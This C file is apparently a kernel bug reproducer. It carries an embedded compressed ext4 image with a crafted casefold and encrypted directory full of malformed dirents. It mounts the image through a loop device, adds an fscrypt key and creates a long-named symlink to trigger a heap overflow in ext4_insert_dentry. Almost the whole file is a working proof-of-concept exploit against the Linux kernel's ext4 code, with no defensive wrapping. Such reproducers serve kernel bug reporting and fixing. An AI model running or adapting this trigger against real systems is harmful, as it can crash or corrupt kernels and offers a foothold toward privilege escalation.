// Crafted ext4 image PoC for KASAN ext4_insert_dentry.
// Builds a casefold+encrypted htree directory whose leaf holds
// fake dirents (file_type 0xDE) with rec_len smaller than the hash-in-dirent
// minimal size; do_split's raw-length heuristic then packs too much into the
// new block and the following insert overflows it.
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <setjmp.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/statvfs.h>
#include <sys/sysmacros.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>
#include <linux/loop.h>

//% BEGIN CODE DERIVED FROM puff.{c,h}

#define MAXBITS 15
#define MAXLCODES 286
#define MAXDCODES 30
#define MAXCODES (MAXLCODES + MAXDCODES)
#define FIXLCODES 288

struct puff_state {
  unsigned char* out;
  unsigned long outlen;
  unsigned long outcnt;
  const unsigned char* in;
  unsigned long inlen;
  unsigned long incnt;
  int bitbuf;
  int bitcnt;
  jmp_buf env;
};
static int puff_bits(struct puff_state* s, int need)
{
  long val = s->bitbuf;
  while (s->bitcnt < need) {
    if (s->incnt == s->inlen)
      longjmp(s->env, 1);
    val |= (long)(s->in[s->incnt++]) << s->bitcnt;
    s->bitcnt += 8;
  }
  s->bitbuf = (int)(val >> need);
  s->bitcnt -= need;
  return (int)(val & ((1L << need) - 1));
}
static int puff_stored(struct puff_state* s)
{
  s->bitbuf = 0;
  s->bitcnt = 0;
  if (s->incnt + 4 > s->inlen)
    return 2;
  unsigned len = s->in[s->incnt++];
  len |= s->in[s->incnt++] << 8;
  if (s->in[s->incnt++] != (~len & 0xff) ||
      s->in[s->incnt++] != ((~len >> 8) & 0xff))
    return -2;
  if (s->incnt + len > s->inlen)
    return 2;
  if (s->outcnt + len > s->outlen)
    return 1;
  for (; len--; s->outcnt++, s->incnt++) {
    if (s->in[s->incnt])
      s->out[s->outcnt] = s->in[s->incnt];
  }
  return 0;
}
struct puff_huffman {
  short* count;
  short* symbol;
};
static int puff_decode(struct puff_state* s, const struct puff_huffman* h)
{
  int first = 0;
  int index = 0;
  int bitbuf = s->bitbuf;
  int left = s->bitcnt;
  int code = first = index = 0;
  int len = 1;
  short* next = h->count + 1;
  while (1) {
    while (left--) {
      code |= bitbuf & 1;
      bitbuf >>= 1;
      int count = *next++;
      if (code - count < first) {
        s->bitbuf = bitbuf;
        s->bitcnt = (s->bitcnt - len) & 7;
        return h->symbol[index + (code - first)];
      }
      index += count;
      first += count;
      first <<= 1;
      code <<= 1;
      len++;
    }
    left = (MAXBITS + 1) - len;
    if (left == 0)
      break;
    if (s->incnt == s->inlen)
      longjmp(s->env, 1);
    bitbuf = s->in[s->incnt++];
    if (left > 8)
      left = 8;
  }
  return -10;
}
static int puff_construct(struct puff_huffman* h, const short* length, int n)
{
  int len;
  for (len = 0; len <= MAXBITS; len++)
    h->count[len] = 0;
  int symbol;
  for (symbol = 0; symbol < n; symbol++)
    (h->count[length[symbol]])++;
  if (h->count[0] == n)
    return 0;
  int left = 1;
  for (len = 1; len <= MAXBITS; len++) {
    left <<= 1;
    left -= h->count[len];
    if (left < 0)
      return left;
  }
  short offs[MAXBITS + 1];
  offs[1] = 0;
  for (len = 1; len < MAXBITS; len++)
    offs[len + 1] = offs[len] + h->count[len];
  for (symbol = 0; symbol < n; symbol++)
    if (length[symbol] != 0)
      h->symbol[offs[length[symbol]]++] = symbol;
  return left;
}
static int puff_codes(struct puff_state* s, const struct puff_huffman* lencode,
                      const struct puff_huffman* distcode)
{
  static const short lens[29] = {3,  4,  5,  6,   7,   8,   9,   10,  11, 13,
                                 15, 17, 19, 23,  27,  31,  35,  43,  51, 59,
                                 67, 83, 99, 115, 131, 163, 195, 227, 258};
  static const short lext[29] = {0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 2, 2, 2,
                                 2, 3, 3, 3, 3, 4, 4, 4, 4, 5, 5, 5, 5, 0};
  static const short dists[30] = {
      1,    2,    3,    4,    5,    7,    9,    13,    17,    25,
      33,   49,   65,   97,   129,  193,  257,  385,   513,   769,
      1025, 1537, 2049, 3073, 4097, 6145, 8193, 12289, 16385, 24577};
  static const short dext[30] = {0, 0, 0,  0,  1,  1,  2,  2,  3,  3,
                                 4, 4, 5,  5,  6,  6,  7,  7,  8,  8,
                                 9, 9, 10, 10, 11, 11, 12, 12, 13, 13};
  int symbol;
  do {
    symbol = puff_decode(s, lencode);
    if (symbol < 0)
      return symbol;
    if (symbol < 256) {
      if (s->outcnt == s->outlen)
        return 1;
      if (symbol)
        s->out[s->outcnt] = symbol;
      s->outcnt++;
    } else if (symbol > 256) {
      symbol -= 257;
      if (symbol >= 29)
        return -10;
      int len = lens[symbol] + puff_bits(s, lext[symbol]);
      symbol = puff_decode(s, distcode);
      if (symbol < 0)
        return symbol;
      unsigned dist = dists[symbol] + puff_bits(s, dext[symbol]);
      if (dist > s->outcnt)
        return -11;
      if (s->outcnt + len > s->outlen)
        return 1;
      while (len--) {
        if (dist <= s->outcnt && s->out[s->outcnt - dist])
          s->out[s->outcnt] = s->out[s->outcnt - dist];
        s->outcnt++;
      }
    }
  } while (symbol != 256);
  return 0;
}
static int puff_fixed(struct puff_state* s)
{
  static int virgin = 1;
  static short lencnt[MAXBITS + 1], lensym[FIXLCODES];
  static short distcnt[MAXBITS + 1], distsym[MAXDCODES];
  static struct puff_huffman lencode, distcode;
  if (virgin) {
    lencode.count = lencnt;
    lencode.symbol = lensym;
    distcode.count = distcnt;
    distcode.symbol = distsym;
    short lengths[FIXLCODES];
    int symbol;
    for (symbol = 0; symbol < 144; symbol++)
      lengths[symbol] = 8;
    for (; symbol < 256; symbol++)
      lengths[symbol] = 9;
    for (; symbol < 280; symbol++)
      lengths[symbol] = 7;
    for (; symbol < FIXLCODES; symbol++)
      lengths[symbol] = 8;
    puff_construct(&lencode, lengths, FIXLCODES);
    for (symbol = 0; symbol < MAXDCODES; symbol++)
      lengths[symbol] = 5;
    puff_construct(&distcode, lengths, MAXDCODES);
    virgin = 0;
  }
  return puff_codes(s, &lencode, &distcode);
}
static int puff_dynamic(struct puff_state* s)
{
  static const short order[19] = {16, 17, 18, 0, 8,  7, 9,  6, 10, 5,
                                  11, 4,  12, 3, 13, 2, 14, 1, 15};
  int nlen = puff_bits(s, 5) + 257;
  int ndist = puff_bits(s, 5) + 1;
  int ncode = puff_bits(s, 4) + 4;
  if (nlen > MAXLCODES || ndist > MAXDCODES)
    return -3;
  short lengths[MAXCODES];
  int index;
  for (index = 0; index < ncode; index++)
    lengths[order[index]] = puff_bits(s, 3);
  for (; index < 19; index++)
    lengths[order[index]] = 0;
  short lencnt[MAXBITS + 1], lensym[MAXLCODES];
  struct puff_huffman lencode = {lencnt, lensym};
  int err = puff_construct(&lencode, lengths, 19);
  if (err != 0)
    return -4;
  index = 0;
  while (index < nlen + ndist) {
    int symbol;
    int len;
    symbol = puff_decode(s, &lencode);
    if (symbol < 0)
      return symbol;
    if (symbol < 16)
      lengths[index++] = symbol;
    else {
      len = 0;
      if (symbol == 16) {
        if (index == 0)
          return -5;
        len = lengths[index - 1];
        symbol = 3 + puff_bits(s, 2);
      } else if (symbol == 17)
        symbol = 3 + puff_bits(s, 3);
      else
        symbol = 11 + puff_bits(s, 7);
      if (index + symbol > nlen + ndist)
        return -6;
      while (symbol--)
        lengths[index++] = len;
    }
  }
  if (lengths[256] == 0)
    return -9;
  err = puff_construct(&lencode, lengths, nlen);
  if (err && (err < 0 || nlen != lencode.count[0] + lencode.count[1]))
    return -7;
  short distcnt[MAXBITS + 1], distsym[MAXDCODES];
  struct puff_huffman distcode = {distcnt, distsym};
  err = puff_construct(&distcode, lengths + nlen, ndist);
  if (err && (err < 0 || ndist != distcode.count[0] + distcode.count[1]))
    return -8;
  return puff_codes(s, &lencode, &distcode);
}
static int puff(unsigned char* dest, unsigned long* destlen,
                const unsigned char* source, unsigned long sourcelen)
{
  struct puff_state s = {
      .out = dest,
      .outlen = *destlen,
      .outcnt = 0,
      .in = source,
      .inlen = sourcelen,
      .incnt = 0,
      .bitbuf = 0,
      .bitcnt = 0,
  };
  int err;
  if (setjmp(s.env) != 0)
    err = 2;
  else {
    int last;
    do {
      last = puff_bits(&s, 1);
      int type = puff_bits(&s, 2);
      err = type == 0 ? puff_stored(&s)
                      : (type == 1 ? puff_fixed(&s)
                                   : (type == 2 ? puff_dynamic(&s) : -1));
      if (err != 0)
        break;
    } while (!last);
  }
  *destlen = s.outcnt;
  return err;
}

//% END CODE DERIVED FROM puff.{c,h}

#define ZLIB_HEADER_WIDTH 2

static int puff_zlib_to_file(const unsigned char* source,
                             unsigned long sourcelen, int dest_fd)
{
  if (sourcelen < ZLIB_HEADER_WIDTH)
    return 0;
  source += ZLIB_HEADER_WIDTH;
  sourcelen -= ZLIB_HEADER_WIDTH;
  const unsigned long max_destlen = 132 << 20;
  void* ret = mmap(0, max_destlen, PROT_WRITE | PROT_READ,
                   MAP_PRIVATE | MAP_ANON, -1, 0);
  if (ret == MAP_FAILED)
    return -1;
  unsigned char* dest = (unsigned char*)ret;
  unsigned long destlen = max_destlen;
  int err = puff(dest, &destlen, source, sourcelen);
  if (err) {
    munmap(dest, max_destlen);
    errno = -err;
    return -1;
  }
  if (write(dest_fd, dest, destlen) != (ssize_t)destlen) {
    munmap(dest, max_destlen);
    return -1;
  }
  return munmap(dest, max_destlen);
}

static unsigned long long procid;
static int g_loop_num = -1;

static int alloc_loop(char *name, size_t n)
{
  int ctl = open("/dev/loop-control", O_RDWR);
  if (ctl < 0)
    return -1;
  int num = ioctl(ctl, LOOP_CTL_GET_FREE);
  close(ctl);
  if (num < 0)
    return -1;
  g_loop_num = num;
  snprintf(name, n, "/dev/loop%d", num);
  if (open(name, O_RDWR) < 0 && errno == ENOENT)
    mknod(name, S_IFBLK | 0600, makedev(7, num));
  return 0;
}

struct fscrypt_key_specifier {
  __u32 type;
  __u32 __reserved;
  union { __u8 __reserved[32]; __u8 identifier[16]; } u;
};
struct fscrypt_add_key_arg {
  struct fscrypt_key_specifier key_spec;
  __u32 raw_size;
  __u32 key_id;
  __u32 __reserved[8];
  __u8 raw[];
};
#define FS_IOC_ADD_ENCRYPTION_KEY _IOWR('f', 23, struct fscrypt_add_key_arg)
#define FSCRYPT_KEY_SPEC_TYPE_IDENTIFIER 2

static const unsigned char zimg[] = {
"\x78\xda\xed\xdd\xbf\x6b\x13\x51\x1c\x00\xf0\x77\x97\xa4\xa6\x49"
"\x34\x08\x8a\x71\x32\x08\x2d\x05\xb1\x14\x0d\xce\xad\x0a\x2e\x82"
"\x83\x9b\x9b\xbf\x0a\xd2\x62\x07\xed\x20\x08\x2a\xe2\xe0\x22\xce"
"\x2e\x82\xa0\xe0\xe4\x9f\xa0\x7f\x80\x93\x3a\x8a\x93\x83\x0a\x55"
"\x41\x07\x11\x69\xbc\x1f\xd5\xd6\x98\x4a\x85\xd0\xd2\xe4\xf3\x39"
"\xde\xbb\xf7\x92\x5c\x72\x77\xef\xbe\x21\xf7\xe5\xc2\x85\x00\x0c"
"\xaa\xc9\xb4\x8a\xf2\x76\x3a\x6b\x2d\x77\x73\xcd\xbc\x4c\x2e\x75"
"\x17\xae\xec\x9e\x09\xa1\xdd\x3e\xf9\x29\xca\x5e\x97\xf7\x97\x97"
"\x4f\x55\xd3\x2a\x0e\x61\x2c\x29\x87\x43\x21\x1c\x49\xba\xbb\x76"
"\xee\x79\x59\x38\x78\xe2\xee\x9d\xd7\xd7\x6e\xbf\xdf\x3b\x75\x6a"
"\x23\xb6\xf5\xd1\xbd\xc6\xe8\xcd\xc7\xc7\xf7\xdf\x38\xfa\x76\xf1"
"\xe1\x8b\xfa\x93\x74\x7d\x6b\x7f\x6c\x57\x6f\x35\x93\x29\x5a\xe5"
"\xb9\xed\x7d\x76\x1c\x8d\xac\x68\x47\xc5\xb5\x2d\x13\x09\xbf\x0d"
"\x57\x48\x4a\x3a\x5c\xa5\x6c\x3c\x5a\x59\x1f\x18\x0c\xed\x7f\x7b"
"\xda\x06\xfa\x57\x7d\x4d\xdf\x03\x40\x1f\x0a\x2b\xce\x7f\x7f\x15"
"\xbf\x8a\x06\xc7\xc2\x54\x7e\x02\xf8\xf7\xf8\x17\xd3\x14\x4e\xa2"
"\x9c\xd5\x95\x2f\x51\x28\x76\x9c\xbb\x8f\xf4\x24\x47\xd2\xb1\x3e"
"\x8e\x3f\x00\x00\x00\x80\x9e\x7a\x96\xe6\x7f\x26\xba\xe5\x7f\xe2"
"\xd0\xc8\xe6\xdd\xf3\x3f\xe9\x75\x33\xa3\x3d\xf8\xfc\x66\x47\x5f"
"\xfe\x67\x7d\x65\xf9\xbf\x72\xf7\xf1\xcf\xc6\xbb\x51\x9e\xec\x36"
"\xfe\x69\x6e\xf0\xc0\xba\x8c\x7f\xfc\x21\x1a\x6e\x65\xad\xb1\xa5"
"\x47\xce\xae\xe1\x7d\xe3\xa5\x8b\x90\x8e\xcd\x7c\xbb\x5e\xbe\xff"
"\xfd\x63\xe9\xd6\xf3\x07\xf3\x87\xde\x2d\x86\x28\x2e\x14\x4b\x43"
"\x5b\xca\xc3\x95\x6a\x6d\xeb\xb6\xba\x23\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\xf8\x5f\xe9\x7d\x9c\x6a\x21\x8a\xc7\x7f\xb7\xe3"
"\x78\x3c\xe9\x54\x93\xf6\x8e\x50\x89\x67\xe7\x2e\x5d\xde\x37\x3d"
"\x37\x7f\xf1\x5c\x7e\xcf\xaf\x57\x85\x52\x3c\x7d\x61\xf6\xfc\x84"
"\x5d\x07\x9b\x5e\xb5\x23\xfe\xbf\x16\xf2\xf8\x07\x06\x44\xd1\x2e"
"\x00\xf1\x0f\x88\x7f\x40\xfc\x03\xe2\x1f\x10\xff\x80\xf8\x07\xc4"
"\x3f\x20\xfe\x01\xf1\x0f\x88\x7f\x60\x33\xa8\x85\xd5\xaf\xff\x1f"
"\x2a\x87\x70\x35\x44\xc9\x04\xf4\xa3\xfc\x3f\x7f\xc5\x37\xa7\x13"
"\xda\x83\xdb\xfe\x11\x7d\x8e\xce\x0c\x18\xd1\x0f\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
"\x00\x00\x00\x00\x00\xc0\x66\xf3\x13\x1c\xc2\x0e\x5c"
};
#define ZIMG_LEN 733

static int add_key_at(int dirfd)
{
  struct fscrypt_add_key_arg *arg = calloc(1, sizeof(*arg) + 32);
  if (!arg)
    return -1;
  arg->key_spec.type = FSCRYPT_KEY_SPEC_TYPE_IDENTIFIER;
  arg->raw_size = 32;
  memset(arg->raw, 0x42, 32);
  int r = ioctl(dirfd, FS_IOC_ADD_ENCRYPTION_KEY, arg);
  int e = errno;
  printf("add_key r=%d errno=%d (%s) ident0=%02x\n", r, e, strerror(e),
         arg->key_spec.u.identifier[0]);
  free(arg);
  return r;
}

static void zero_reserved_clusters(const char *loop)
{
  char path[128];
  const char *base = strrchr(loop, '/');
  base = base ? base + 1 : loop;
  snprintf(path, sizeof(path), "/sys/fs/ext4/%s/reserved_clusters", base);
  int fd = open(path, O_WRONLY);
  if (fd < 0) {
    printf("open %s errno=%d (%s)\n", path, errno, strerror(errno));
    return;
  }
  ssize_t w = write(fd, "0", 1);
  printf("reserved_clusters write=%zd errno=%d (%s)\n", w, errno,
         strerror(errno));
  close(fd);
}

static int setup_mount(void)
{
  char loopname[64];
  memset(loopname, 0, sizeof(loopname));
  int memfd = syscall(__NR_memfd_create, "img", 0);
  if (memfd < 0) {
    perror("memfd_create");
    return -1;
  }
  if (puff_zlib_to_file(zimg, ZIMG_LEN, memfd)) {
    perror("puff");
    return -1;
  }
  if (alloc_loop(loopname, sizeof(loopname))) {
    perror("alloc_loop");
    return -1;
  }
  int loopfd = open(loopname, O_RDWR);
  if (loopfd < 0) {
    perror("open loop");
    return -1;
  }
  if (ioctl(loopfd, LOOP_SET_FD, memfd)) {
    printf("LOOP_SET_FD errno=%d (%s)\n", errno, strerror(errno));
    return -1;
  }
  close(memfd);
  close(loopfd);
  mkdir("./mnt", 0777);
  int mr = mount(loopname, "./mnt", "ext4", 0, "");
  printf("mount r=%d errno=%d (%s) loop=%s\n", mr, errno, strerror(errno),
         loopname);
  if (mr)
    return -1;
  zero_reserved_clusters(loopname);
  return 0;
}

static void one_attempt(void)
{
  if (setup_mount())
    return;
  int dfd = open("./mnt", O_RDONLY | O_DIRECTORY);
  printf("open mnt fd=%d errno=%d\n", dfd, errno);
  if (dfd < 0)
    return;
  add_key_at(dfd);
  close(dfd);
  int cr = chdir("./mnt/file0");
  printf("chdir file0 r=%d errno=%d (%s)\n", cr, errno, strerror(errno));
  if (cr) {
    umount2("./mnt", MNT_DETACH);
    return;
  }
  char name[241];
  memset(name, 'a', 240);
  name[240] = 0;
  int sr = symlink("./file0", name);
  printf("symlink r=%d errno=%d (%s)\n", sr, errno, strerror(errno));
  fflush(stdout);
}

int main(void)
{
    one_attempt();
  printf("DONE\n");
  fflush(stdout);
  return 0;
}
